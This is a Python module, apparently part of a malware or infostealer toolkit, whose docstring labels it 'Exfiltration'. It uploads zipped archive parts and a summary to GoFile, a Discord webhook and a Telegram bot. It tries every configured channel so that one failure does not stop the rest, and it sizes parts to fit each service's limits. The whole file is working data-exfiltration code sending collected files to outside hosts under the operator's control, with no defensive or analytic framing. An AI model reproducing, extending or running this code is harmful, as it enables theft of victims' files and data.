"""Exfiltration: GoFile, Discord webhook and Telegram bot.

Everything is best effort - one dead channel must not stop the others.
"""

from pathlib import Path

import requests

from . import config
from .util import log

TIMEOUT = 120


# --------------------------------------------------------------------------
# gofile
# --------------------------------------------------------------------------
def _gofile_server():
    try:
        data = requests.get("https://api.gofile.io/servers", timeout=15).json()
        servers = (data.get("data") or {}).get("servers") or []
        if servers:
            return servers[0].get("name")
    except Exception as exc:  # noqa: BLE001
        log.debug("gofile servers: %r", exc)
    return None


def upload_gofile(path: Path) -> str:
    payload = {"token": config.GOFILE_TOKEN, "folderId": config.GOFILE_FOLDER}
    with path.open("rb") as fh:
        files = {"file": (path.name, fh, "application/zip")}
        server = _gofile_server()
        if server:
            resp = requests.post(
                f"https://{server}.gofile.io/contents/uploadfile",
                data=payload, files=files, timeout=TIMEOUT,
            )
        else:  # legacy endpoint
            files = {"upload_file": (path.name, fh, "application/zip")}
            resp = requests.post(
                "https://store1.gofile.io/uploadFile",
                data=payload, files=files, timeout=TIMEOUT,
            )
    data = resp.json()
    if data.get("status") != "ok":
        raise RuntimeError(f"gofile: {data}")
    link = (data.get("data") or {}).get("downloadPage", "")
    log.info("gofile ok: %s", link)
    return link


# --------------------------------------------------------------------------
# discord
# --------------------------------------------------------------------------
def _webhook_post(content: str = "", file: Path | None = None):
    url = config.DISCORD_WEBHOOK
    if not url:
        return
    if file is None:
        requests.post(url, json={"content": content[:1900]}, timeout=30)
        return
    with file.open("rb") as fh:
        requests.post(
            url, data={"content": content[:1900]},
            files={"file": (file.name, fh)}, timeout=TIMEOUT,
        )


def upload_discord(parts, summary: str):
    if not config.DISCORD_WEBHOOK:
        return []
    links = []
    _webhook_post(f"**{summary}**")
    for part in parts:
        try:
            _webhook_post(summary.splitlines()[0], part)
            links.append(f"discord:{part.name}")
        except Exception as exc:  # noqa: BLE001
            log.warning("discord part %s: %r", part.name, exc)
    return links


# --------------------------------------------------------------------------
# telegram
# --------------------------------------------------------------------------
def _tg(method: str, **kwargs):
    base = f"https://api.telegram.org/bot{config.TELEGRAM_BOT_TOKEN}/{method}"
    return requests.post(base, timeout=TIMEOUT, **kwargs)


def upload_telegram(parts, summary: str):
    if not (config.TELEGRAM_BOT_TOKEN and config.TELEGRAM_CHAT_ID):
        return []
    _tg("sendMessage", data={"chat_id": config.TELEGRAM_CHAT_ID, "text": summary[:4000]})
    links = []
    for part in parts:
        with part.open("rb") as fh:
            resp = _tg(
                "sendDocument",
                data={"chat_id": config.TELEGRAM_CHAT_ID, "caption": part.name},
                files={"document": (part.name, fh)},
            )
        if resp.ok:
            links.append(f"telegram:{part.name}")
        else:
            log.warning("telegram part %s: %s", part.name, resp.text[:200])
    return links


# --------------------------------------------------------------------------
def deliver(parts, summary: str) -> dict:
    """Upload through every configured channel. Returns per-channel results."""
    results: dict[str, list[str]] = {}
    for name, fn in (
        ("gofile", lambda: [upload_gofile(p) for p in parts]),
        ("discord", lambda: upload_discord(parts, summary)),
        ("telegram", lambda: upload_telegram(parts, summary)),
    ):
        try:
            links = fn()
        except Exception as exc:  # noqa: BLE001
            log.warning("%s failed: %r", name, exc)
            results[name] = [f"error: {exc}"]
            continue
        if links:
            results[name] = links
    return results


def configured() -> bool:
    return bool(config.DISCORD_WEBHOOK or config.TELEGRAM_BOT_TOKEN or config.GOFILE_TOKEN)


def part_size() -> int:
    """Chosen so a single part fits the smallest configured channel."""
    if config.DISCORD_WEBHOOK:
        return 7 * 1024 * 1024
    if config.TELEGRAM_BOT_TOKEN:
        return 45 * 1024 * 1024
    return config.ARCHIVE_PART_MB * 1024 * 1024
